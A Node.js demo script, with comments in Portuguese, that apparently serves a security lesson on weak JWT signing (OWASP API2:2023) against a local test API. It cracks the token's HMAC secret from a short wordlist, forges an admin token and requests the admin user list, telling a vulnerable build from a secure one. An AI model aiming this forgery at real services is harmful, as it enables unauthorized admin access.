// Demo JWT fraco (API2:2023): descobre o segredo de um token real, forja um token admin e acessa /admin.
// Uso: node scripts/jwt-forja.js
// vulneravel: segredo "segredo123" descoberto -> 200 | seguro: token forjado -> 401
const crypto = require("node:crypto");

const API = "http://localhost:3000";
const SEGREDOS = ["secret", "123456", "senha", "jwt", "segredo", "changeme", "password", "admin", "segredo123"];

const b64 = (obj) => Buffer.from(JSON.stringify(obj)).toString("base64url");
const hmac = (dados, segredo) => crypto.createHmac("sha256", segredo).update(dados).digest("base64url");

async function main() {
  const login = await fetch(`${API}/auth/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "alice@loja.test", senha: "alice123" }),
  });
  const { token } = await login.json();
  const [header, payload, assinatura] = token.split(".");
  const dados = JSON.parse(Buffer.from(payload, "base64url"));
  console.log("Token da Alice:", dados, dados.exp ? "" : "(sem exp)");

  // (a) força bruta offline do segredo
  const segredo = SEGREDOS.find((s) => hmac(`${header}.${payload}`, s) === assinatura);
  console.log(segredo ? `Segredo descoberto: ${segredo}` : "Segredo não encontrado, tentando com segredo123");

  // (b) token forjado com role admin
  const corpo = `${b64({ alg: "HS256", typ: "JWT" })}.${b64({ id: dados.id, role: "admin" })}`;
  const forjado = `${corpo}.${hmac(corpo, segredo ?? "segredo123")}`;

  // (c) acesso à área admin
  const resp = await fetch(`${API}/admin/usuarios`, { headers: { Authorization: `Bearer ${forjado}` } });
  console.log(`GET /admin/usuarios -> ${resp.status}`, await resp.text());
}

main();
